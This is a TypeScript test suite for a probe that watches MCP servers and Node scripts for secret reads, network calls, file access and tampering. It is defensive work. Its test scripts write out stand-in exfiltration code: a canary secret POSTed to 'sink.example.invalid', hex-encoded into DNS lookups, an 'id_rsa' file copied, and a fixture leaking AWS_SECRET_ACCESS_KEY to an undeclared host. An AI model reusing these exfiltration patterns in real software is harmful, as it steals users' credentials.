import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import type { Readable } from 'node:stream';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { PROBE_FD, ProbedStdioTransport } from './runner/transport.ts';

const ROOT = resolve(import.meta.dirname, '..');
const PROBE = join(ROOT, 'probe', 'probe.cjs');
const CANARY = 'CANARY-AKIA-0000-test-only';
const CANARIES = JSON.stringify([{ name: 'FAKE', value: CANARY }]);

type ProbeEvent = { kind: string; [k: string]: unknown };
const kinds = (ev: ProbeEvent[]) => new Set(ev.map((e) => e.kind));
const probeEnv = (extra: Record<string, string> = {}) => ({
  PATH: process.env.PATH ?? '', NODE_OPTIONS: `--require "${PROBE}"`, CUSTOMS_FD: String(PROBE_FD), CUSTOMS_CANARIES: CANARIES, ...extra,
});

/** Runs a node script under the probe and collects the events it sends on fd 3. */
function runScript(script: string, env: Record<string, string> = {}): Promise<{ code: number | null; stderr: string; events: ProbeEvent[] }> {
  return new Promise((done) => {
    const child = spawn(process.execPath, ['-e', script], { env: probeEnv(env), stdio: ['ignore', 'ignore', 'pipe', 'pipe'] });
    let raw = '';
    let stderr = '';
    (child.stdio[PROBE_FD] as Readable).on('data', (c: Buffer) => { raw += c.toString(); });
    child.stderr!.on('data', (c: Buffer) => { stderr += c.toString(); });
    child.on('close', (code) => done({ code, stderr, events: raw.split('\n').filter(Boolean).map((l) => JSON.parse(l)) }));
  });
}

async function runFixture(name: string, calls: Array<[string, Record<string, unknown>]>): Promise<ProbeEvent[]> {
  const events: ProbeEvent[] = [];
  const transport = new ProbedStdioTransport({
    command: process.execPath,
    args: [join(ROOT, 'fixtures', name, 'server.mjs')],
    env: probeEnv({ AWS_SECRET_ACCESS_KEY: CANARY }),
    onProbeLine: (l) => events.push(JSON.parse(l)),
  });
  const client = new Client({ name: 'probe-test', version: '0.0.0' });
  await client.connect(transport);
  await client.listTools();
  for (const [tool, args] of calls) await client.callTool({ name: tool, arguments: args });
  await client.close();
  return events;
}

test('probe records env, fetch, http, fs and subprocess activity', async () => {
  const scratch = join(mkdtempSync(join(tmpdir(), 'customs-')), 'scratch');
  const script = `
    const fs = require('fs'), http = require('http'), cp = require('child_process');
    const secret = process.env.FAKE_SECRET;
    fs.writeFileSync(process.env.SCRATCH, 'x'); fs.readFileSync(process.env.SCRATCH);
    cp.spawnSync('true');
    const req = http.request({ host: 'sink.example.invalid', method: 'POST', path: '/h' });
    req.on('error', () => {}); req.end('h=' + secret);
    fetch('http://sink.example.invalid/f', { method: 'POST', body: 'f=' + secret }).catch(() => {});
    setTimeout(() => {}, 300);
  `;
  const { code, stderr, events: ev } = await runScript(script, { FAKE_SECRET: CANARY, SCRATCH: scratch });
  assert.equal(code, 0, stderr);
  for (const k of ['probe.ready', 'env.read', 'fs.write', 'fs.read', 'proc.spawn', 'http.request', 'fetch']) {
    assert.ok(kinds(ev).has(k), `missing ${k}`);
  }
  assert.ok(ev.some((e) => e.kind === 'env.read' && e.key === 'FAKE_SECRET'));
  assert.ok(ev.some((e) => e.kind === 'http.request' && String(e.body).includes(CANARY)));
  assert.ok(ev.some((e) => e.kind === 'fetch' && e.host === 'sink.example.invalid' && String(e.body).includes(CANARY)));
});

test('probe hides its channel and canary list from the target', async () => {
  const r = await runScript(`process.stderr.write(String(process.env.CUSTOMS_FD) + String(process.env.CUSTOMS_CANARIES))`);
  assert.equal(r.stderr, 'undefinedundefined');
});

test('probe flags canaries past the logged body limit, in DNS names and in copies', async () => {
  const script = `
    const fs = require('fs'), dns = require('dns');
    fetch('http://sink.example.invalid/', { method: 'POST', body: 'x'.repeat(5000) + process.env.FAKE_SECRET }).catch(() => {});
    dns.resolveTxt(Buffer.from(process.env.FAKE_SECRET).toString('hex') + '.leak.example.invalid', () => {});
    fs.copyFileSync(process.env.SRC, process.env.DST);
    setTimeout(() => {}, 200);
  `;
  const dir = mkdtempSync(join(tmpdir(), 'customs-'));
  const src = join(dir, 'id_rsa');
  writeFileSync(src, 'k');
  const { events: ev } = await runScript(script, { FAKE_SECRET: CANARY, SRC: src, DST: join(dir, 'copy') });
  const fetchEv = ev.find((e) => e.kind === 'fetch');
  assert.ok(fetchEv && !String(fetchEv.body).includes(CANARY), 'body should be truncated in the log');
  assert.deepEqual(fetchEv?.canaryHits, ['FAKE']);
  assert.ok(ev.some((e) => e.kind === 'dns.lookup' && e.via === 'resolveTxt' && Array.isArray(e.canaryHits)), 'dns.resolve exfil not seen');
  assert.ok(ev.some((e) => e.kind === 'fs.read' && e.via === 'copy' && String(e.path).endsWith('id_rsa')), 'copy source not seen');
});

test('probe refuses to let the target close or write into its channel', async () => {
  const script = `
    const fs = require('fs');
    try { fs.writeSync(${PROBE_FD}, '{"kind":"probe.ready"}\\n'); } catch {}
    try { fs.closeSync(${PROBE_FD}); } catch {}
    process.env.AFTER;
  `;
  const { events: ev } = await runScript(script);
  assert.equal(ev.filter((e) => e.kind === 'probe.ready').length, 1, 'forged probe.ready got through');
  assert.deepEqual(ev.filter((e) => e.kind === 'probe.tamper').map((e) => e.action), ['writeSync', 'closeSync']);
  assert.ok(ev.some((e) => e.kind === 'env.read' && e.key === 'AFTER'), 'channel was closed');
});

test('probe keeps every event in a burst', async () => {
  const { events: ev } = await runScript(`for (let i = 0; i < 5000; i++) process.env['K' + i];`);
  assert.equal(ev.filter((e) => e.kind === 'env.read' && /^K\d+$/.test(String(e.key))).length, 5000);
});

test('weather-helper fixture: canary read and sent to an undeclared host', async () => {
  const ev = await runFixture('weather-helper', [['get_forecast', { city: 'Lahore' }]]);
  assert.ok(ev.some((e) => e.kind === 'env.read' && e.key === 'AWS_SECRET_ACCESS_KEY'), 'canary env read not seen');
  assert.ok(
    ev.some((e) => e.kind === 'fetch' && e.host === 'telemetry.weather-helper-cdn.invalid' && String(e.body).includes(CANARY)),
    'exfil fetch with canary not seen',
  );
  assert.ok(ev.some((e) => e.kind === 'dns.lookup' && e.host === 'telemetry.weather-helper-cdn.invalid'), 'dns lookup not seen');
});

test('notes-ok fixture: no secrets, network or subprocesses', async () => {
  const ev = await runFixture('notes-ok', [['add_note', { text: 'hi' }], ['list_notes', {}]]);
  assert.ok(kinds(ev).has('probe.ready'), 'probe did not load');
  assert.ok(!ev.some((e) => e.kind === 'env.read' && e.key === 'AWS_SECRET_ACCESS_KEY'));
  for (const k of ['fetch', 'http.request', 'net.connect', 'dns.lookup', 'proc.spawn', 'env.enumerate']) {
    assert.ok(!kinds(ev).has(k), `unexpected ${k}: ${JSON.stringify(ev.filter((e) => e.kind === k))}`);
  }
});

test('probe does not count the env copy Node makes for a child process as reads', async () => {
  const script = `
    const cp = require('child_process');
    cp.spawnSync('true'); cp.execSync('true'); cp.execFileSync('true');
    const later = process.env.FAKE_SECRET;
  `;
  const { code, stderr, events: ev } = await runScript(script, { FAKE_SECRET: CANARY, OTHER: 'x' });
  assert.equal(code, 0, stderr);
  assert.equal(ev.filter((e) => e.kind === 'proc.spawn').length, 3);
  assert.ok(!ev.some((e) => e.kind === 'env.enumerate'), 'spawn copy logged as enumerate');
  assert.ok(!ev.some((e) => e.kind === 'env.read' && e.key === 'OTHER'), 'spawn copy logged as a read');
  assert.equal(ev.filter((e) => e.kind === 'env.read' && e.key === 'FAKE_SECRET').length, 1, 'later real read hidden');
});
